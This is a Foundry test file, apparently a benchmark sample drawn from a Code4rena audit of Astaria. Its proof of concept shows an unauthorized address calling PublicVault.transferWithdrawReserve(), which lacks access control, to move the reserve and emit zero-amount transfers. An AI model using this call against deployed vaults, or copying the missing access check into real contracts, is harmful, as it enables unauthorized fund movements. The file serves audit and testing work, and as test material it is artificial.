// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-01-astaria__M32
// Bug: PublicVault.transferWithdrawReserve() is public with no access control, allowing any caller to trigger reserve transfers (including 0-amount transfers).
// Test: After epoch 0 is processed, an unauthorized attacker calls transferWithdrawReserve() to drain withdrawReserve to WithdrawProxy and can repeatedly trigger 0-amount transfers.

pragma solidity ^0.8.17;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2023-01-astaria/M32_PublicVault.sol";

contract MockERC20 {
    string public name = "MockToken";
    string public symbol = "MCK";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "bal");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "bal");
        if (allowance[from][msg.sender] != type(uint256).max) {
            require(allowance[from][msg.sender] >= amount, "allow");
            allowance[from][msg.sender] -= amount;
        }
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract MockRouter {
    address public impl;
    bool public paused = false;

    constructor(address _impl) {
        impl = _impl;
    }

    function BEACON_PROXY_IMPLEMENTATION() external view returns (address) {
        return impl;
    }
}

contract PublicVault_poc is Test {
    MockERC20 public token;
    WithdrawProxy public withdrawProxyImpl;
    MockRouter public router;
    PublicVault public vaultImpl;
    PublicVault public vault;

    address public owner = address(0x1111);
    address public victim = address(0xCAFE);
    address public attacker = address(0xBEEF);

    uint256 constant EPOCH_LENGTH = 7 days;

    function setUp() public {
        vm.warp(1000);
        token = new MockERC20();
        withdrawProxyImpl = new WithdrawProxy();
        router = new MockRouter(address(withdrawProxyImpl));
        vaultImpl = new PublicVault();

        bytes memory args = abi.encodePacked(
            address(router),
            uint8(0),
            owner,
            address(token),
            block.timestamp,
            EPOCH_LENGTH,
            uint256(0)
        );
        vault = PublicVault(ClonesWithImmutableArgs.clone(address(vaultImpl), args));

        vm.prank(address(router));
        vault.init(
            IVaultImplementation.InitParams({
                delegate: address(0),
                allowListEnabled: false,
                allowList: new address[](0),
                depositCap: type(uint88).max
            })
        );

        token.mint(victim, 100e18);
        vm.startPrank(victim);
        token.approve(address(vault), 100e18);
        vault.deposit(100e18, victim);
        vault.redeemFutureEpoch(100e18, victim, victim, 0);
        vm.stopPrank();

        // Advance past epoch 0 and process epoch
        vm.warp(block.timestamp + EPOCH_LENGTH + 1);
        vault.processEpoch();
    }

    function test_transferWithdrawReserve_unauthorizedAndZeroTransfer() public {
        WithdrawProxy wp = vault.getWithdrawProxy(0);
        assertTrue(address(wp) != address(0), "withdrawProxy should exist");
        assertEq(vault.getWithdrawReserve(), 100e18, "withdrawReserve should be 100e18");
        assertEq(token.balanceOf(address(wp)), 0, "wp balance should be 0 before");

        // Unauthorized attacker triggers transferWithdrawReserve()
        vm.prank(attacker);
        vault.transferWithdrawReserve();

        assertEq(vault.getWithdrawReserve(), 0, "withdrawReserve drained");
        assertEq(token.balanceOf(address(wp)), 100e18, "funds moved to withdrawProxy");

        // Unauthorized attacker can also trigger a 0-amount transferWithdrawReserve()
        vm.prank(attacker);
        vm.expectEmit(false, false, false, true, address(vault));
        emit IPublicVault.WithdrawReserveTransferred(0);
        vault.transferWithdrawReserve();
    }
}
